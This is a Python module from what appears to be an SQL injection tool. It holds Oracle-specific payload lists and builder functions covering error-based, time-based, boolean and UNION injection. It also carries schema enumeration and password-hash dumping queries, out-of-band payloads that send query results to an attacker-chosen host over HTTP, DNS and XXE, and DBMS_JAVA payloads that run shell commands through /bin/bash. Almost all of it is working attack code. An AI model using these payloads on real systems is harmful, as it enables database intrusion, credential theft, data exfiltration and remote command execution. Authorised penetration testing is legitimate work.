"""Oracle Database specific SQL injection payloads."""

from typing import List, Dict


class OraclePayloads:
    """Oracle-specific SQL injection payloads and techniques."""

    # Oracle-specific error-based payloads
    ERROR_BASED = [
        # UTL_INADDR technique
        "' AND 1=utl_inaddr.get_host_name((SELECT banner FROM v$version WHERE rownum=1))-- -",
        "' AND 1=utl_inaddr.get_host_name((SELECT user FROM dual))-- -",

        # CTXSYS.DRITHSX.SN technique
        "' AND 1=CTXSYS.DRITHSX.SN(user,(SELECT banner FROM v$version WHERE rownum=1))-- -",
        "' AND 1=CTXSYS.DRITHSX.SN(user,(SELECT user FROM dual))-- -",

        # XMLType technique
        "' AND 1337=(SELECT UPPER(XMLType(CHR(60)||CHR(58)||'~'||(SELECT banner FROM v$version WHERE rownum=1)||'~'||CHR(62))) FROM DUAL)-- -",
        "' AND 1337=(SELECT UPPER(XMLType(CHR(60)||CHR(58)||'~'||(SELECT user FROM dual)||'~'||CHR(62))) FROM DUAL)-- -",

        # DBMS_UTILITY.SQLID_TO_SQLHASH technique
        "' AND 1337=DBMS_UTILITY.SQLID_TO_SQLHASH('~'||(SELECT banner FROM v$version WHERE rownum=1)||'~')-- -",
        "' AND 1337=DBMS_UTILITY.SQLID_TO_SQLHASH('~'||(SELECT user FROM dual)||'~')-- -",

        # ordsys.ord_dicom.getmappingxpath technique
        "' AND 1=ordsys.ord_dicom.getmappingxpath((SELECT banner FROM v$version WHERE rownum=1),user,user)-- -",

        # XDBURITYPE technique
        "'||XDBURITYPE((SELECT banner FROM v$version WHERE rownum=1)).getblob()-- -",
        "'||XDBURITYPE((SELECT user FROM dual)).getclob()-- -",

        # Numeric context
        " AND 1=utl_inaddr.get_host_name((SELECT banner FROM v$version WHERE rownum=1))-- -",
        " AND 1337=DBMS_UTILITY.SQLID_TO_SQLHASH('~'||(SELECT user FROM dual)||'~')-- -",
    ]

    # Oracle time-based payloads (DBMS_PIPE.RECEIVE_MESSAGE)
    TIME_BASED = [
        # String context
        "' AND 1337=DBMS_PIPE.RECEIVE_MESSAGE('a',5)-- -",
        "' AND 1=DBMS_PIPE.RECEIVE_MESSAGE(CHR(65),5)-- -",
        "'||DBMS_PIPE.RECEIVE_MESSAGE('a',5)-- -",

        # Conditional time-based
        "' AND 1337=(CASE WHEN (1=1) THEN DBMS_PIPE.RECEIVE_MESSAGE('a',5) ELSE 1337 END)-- -",
        "' AND 1337=(CASE WHEN (1=2) THEN 1337 ELSE DBMS_PIPE.RECEIVE_MESSAGE('a',5) END)-- -",

        # Numeric context
        " AND 1337=DBMS_PIPE.RECEIVE_MESSAGE('a',5)-- -",
        " AND 1=(CASE WHEN (1=1) THEN DBMS_PIPE.RECEIVE_MESSAGE('a',5) ELSE 1 END)-- -",

        # Parentheses variations
        "') AND 1337=DBMS_PIPE.RECEIVE_MESSAGE('a',5)-- -",
        "')) AND 1337=DBMS_PIPE.RECEIVE_MESSAGE('a',5)-- -",

        # UTL_HTTP (if available - causes delay on invalid host)
        "'||(SELECT UTL_HTTP.REQUEST('http://127.0.0.1:9999') FROM dual)-- -",
    ]

    # Oracle boolean-based payloads
    BOOLEAN_BASED = [
        {"true": "' AND 1=1-- -", "false": "' AND 1=2-- -"},
        {"true": "' AND 'a'='a'-- -", "false": "' AND 'a'='b'-- -"},
        {"true": " AND 1=1-- -", "false": " AND 1=2-- -"},
        {"true": "' AND ROWNUM=1-- -", "false": "' AND ROWNUM=2-- -"},
        {"true": "' AND LENGTH('a')=1-- -", "false": "' AND LENGTH('a')=2-- -"},
        {"true": "' AND ASCII('a')=97-- -", "false": "' AND ASCII('a')=98-- -"},
        {"true": "' AND (SELECT 1 FROM dual WHERE 1=1) IS NOT NULL-- -",
         "false": "' AND (SELECT 1 FROM dual WHERE 1=2) IS NOT NULL-- -"},
    ]

    # Oracle UNION-based payloads
    UNION_BASED = [
        "' UNION SELECT NULL FROM dual-- -",
        "' UNION SELECT NULL,NULL FROM dual-- -",
        "' UNION SELECT NULL,NULL,NULL FROM dual-- -",
        "' UNION SELECT NULL,NULL,NULL,NULL FROM dual-- -",
        "' UNION SELECT NULL,NULL,NULL,NULL,NULL FROM dual-- -",
        " UNION SELECT NULL FROM dual-- -",
        " UNION SELECT NULL,NULL FROM dual-- -",
    ]

    # Oracle information extraction queries
    INFO_QUERIES = {
        'version': "SELECT banner FROM v$version WHERE rownum=1",
        'version_tnslsnr': "SELECT banner FROM v$version WHERE banner LIKE 'TNS%'",
        'version_instance': "SELECT version FROM v$instance",
        'user': "SELECT user FROM dual",
        'current_user': "SELECT SYS_CONTEXT('USERENV','CURRENT_USER') FROM dual",
        'database': "SELECT global_name FROM global_name",
        'database_name': "SELECT name FROM V$DATABASE",
        'instance_name': "SELECT instance_name FROM V$INSTANCE",
        'db_name': "SELECT SYS.DATABASE_NAME FROM DUAL",
        'current_schema': "SELECT SYS_CONTEXT('USERENV','CURRENT_SCHEMA') FROM dual",
        'hostname': "SELECT UTL_INADDR.get_host_name FROM dual",
        'host_address': "SELECT UTL_INADDR.get_host_address FROM dual",
    }

    # Oracle schema enumeration queries
    SCHEMA_QUERIES = {
        'databases': "SELECT DISTINCT owner FROM all_tables",
        'tables': "SELECT table_name FROM all_tables",
        'tables_owner': "SELECT table_name FROM all_tables WHERE owner='{owner}'",
        'columns': "SELECT column_name FROM all_tab_columns WHERE table_name='{table}'",
        'columns_owner': "SELECT column_name FROM all_tab_columns WHERE table_name='{table}' AND owner='{owner}'",
        'tables_with_pass': "SELECT owner, table_name FROM all_tab_columns WHERE column_name LIKE '%PASS%'",
    }

    # Oracle database credentials
    CREDENTIAL_QUERIES = {
        'all_users': "SELECT username FROM all_users",
        'sys_users_10g': "SELECT name, password FROM sys.user$",  # <= 10g
        'sys_users_11g': "SELECT name, spare4 FROM sys.user$",  # <= 11g
    }

    # Oracle Out-of-Band payloads
    OOB_PAYLOADS = [
        # XXE OOB
        "'||(SELECT EXTRACTVALUE(xmltype('<?xml version=\"1.0\" encoding=\"UTF-8\"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM \"http://{host}/\"> %remote;]>'),'/l') FROM dual)-- -",

        # UTL_HTTP
        "'||(SELECT UTL_HTTP.REQUEST('http://{host}/'||(SELECT user FROM dual)) FROM dual)-- -",

        # UTL_INADDR (DNS)
        "'||(SELECT UTL_INADDR.get_host_address((SELECT user FROM dual)||'.{host}') FROM dual)-- -",

        # HTTPURITYPE
        "'||(SELECT HTTPURITYPE('http://{host}/'||(SELECT user FROM dual)).getclob() FROM dual)-- -",
    ]

    # Oracle Java execution (if available)
    JAVA_EXEC = [
        "SELECT DBMS_JAVA_TEST.FUNCALL('oracle/aurora/util/Wrapper','main','/bin/bash','-c','{cmd}') FROM DUAL",
        "SELECT DBMS_JAVA.RUNJAVA('oracle/aurora/util/Wrapper /bin/bash -c {cmd}') FROM DUAL",
    ]

    # Oracle comment variations
    COMMENTS = [
        "--",
        "-- -",
        "/**/",
    ]

    @classmethod
    def get_error_payload(cls, query: str, technique: str = 'utl_inaddr') -> str:
        """Build error-based extraction payload."""
        templates = {
            'utl_inaddr': f"' AND 1=utl_inaddr.get_host_name(({query}))-- -",
            'ctxsys': f"' AND 1=CTXSYS.DRITHSX.SN(user,({query}))-- -",
            'xmltype': f"' AND 1337=(SELECT UPPER(XMLType(CHR(60)||CHR(58)||'~'||({query})||'~'||CHR(62))) FROM DUAL)-- -",
            'dbms_utility': f"' AND 1337=DBMS_UTILITY.SQLID_TO_SQLHASH('~'||({query})||'~')-- -",
        }
        return templates.get(technique, templates['utl_inaddr'])

    @classmethod
    def get_time_payload(cls, condition: str, delay: int = 5) -> str:
        """Build conditional time-based payload."""
        return f"' AND 1337=(CASE WHEN ({condition}) THEN DBMS_PIPE.RECEIVE_MESSAGE('a',{delay}) ELSE 1337 END)-- -"

    @classmethod
    def get_union_payload(cls, columns: int, position: int, query: str) -> str:
        """Build UNION-based extraction payload."""
        cols = ['NULL'] * columns
        cols[position] = f"({query})"
        return f"' UNION SELECT {','.join(cols)} FROM dual-- -"

    @classmethod
    def get_blind_extraction_payload(cls, query: str, position: int, char: str) -> str:
        """Build boolean blind extraction payload."""
        return f"' AND SUBSTR(({query}),{position},1)='{char}'-- -"

    @classmethod
    def get_oob_payload(cls, host: str, query: str = None) -> str:
        """Build OOB HTTP exfiltration payload."""
        if query:
            return f"'||(SELECT UTL_HTTP.REQUEST('http://{host}/'||({query})) FROM dual)-- -"
        return f"'||(SELECT UTL_HTTP.REQUEST('http://{host}/test') FROM dual)-- -"
